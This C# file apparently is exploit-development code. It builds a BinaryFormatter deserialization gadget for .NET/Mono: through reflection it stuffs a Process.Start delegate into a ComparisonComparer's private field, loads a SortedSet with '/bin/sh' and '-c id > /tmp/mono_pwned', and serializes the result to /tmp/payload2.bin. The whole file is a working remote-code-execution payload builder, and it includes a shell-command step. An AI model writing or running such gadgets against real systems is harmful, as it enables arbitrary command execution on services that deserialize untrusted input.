using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.Reflection;

class Probe1 {
    static void Main() {
        // C: CreateDelegate looseness
        try {
            var d = Delegate.CreateDelegate(typeof(Comparison<string>), typeof(Process), "Start");
            Console.WriteLine("[+] CreateDelegate(Comparison<string>, Process, Start) BOUND: " + d);
        } catch (Exception e) { Console.WriteLine("[-] CreateDelegate strict: " + e.GetType().Name + ": " + e.Message); }

        // B: direct field confusion — stuff Func into Comparison<string> field via reflection, then serialize
        try {
            var func = new Func<string, string, Process>(Process.Start);
            var ctor = typeof(Comparer<string>).Assembly.GetType("System.Collections.Generic.ComparisonComparer`1")
                        .MakeGenericType(typeof(string))
                        .GetConstructors(BindingFlags.NonPublic|BindingFlags.Public|BindingFlags.Instance)[0];
            Console.WriteLine("[*] ComparisonComparer ctor: " + ctor);
            object comp = ctor.Invoke(new object[]{ new Comparison<string>(String.Compare) });
            var fld = comp.GetType().GetField("_comparison", BindingFlags.NonPublic|BindingFlags.Instance)
                   ?? comp.GetType().GetField("comparison", BindingFlags.NonPublic|BindingFlags.Instance);
            Console.WriteLine("[*] field: " + fld);
            fld.SetValue(comp, func);   // readonly instance field — Mono usually allows
            Console.WriteLine("[+] stuffed Func into Comparison<string> field");

            var set = new SortedSet<string>((IComparer<string>)comp);
            set.Add("/bin/sh");
            set.Add("-c id > /tmp/mono_pwned 2>&1");
            Console.WriteLine("[+] set built, count=" + set.Count);

            var bf = new System.Runtime.Serialization.Formatters.Binary.BinaryFormatter();
            using (var ms = new System.IO.MemoryStream()) {
                bf.Serialize(ms, set);
                System.IO.File.WriteAllBytes("/tmp/payload2.bin", ms.ToArray());
                Console.WriteLine("[+] serialized " + ms.Length + " bytes");
            }
        } catch (Exception e) { Console.WriteLine("[-] field-confusion build: " + e.GetType().Name + ": " + e.Message); }
    }
}
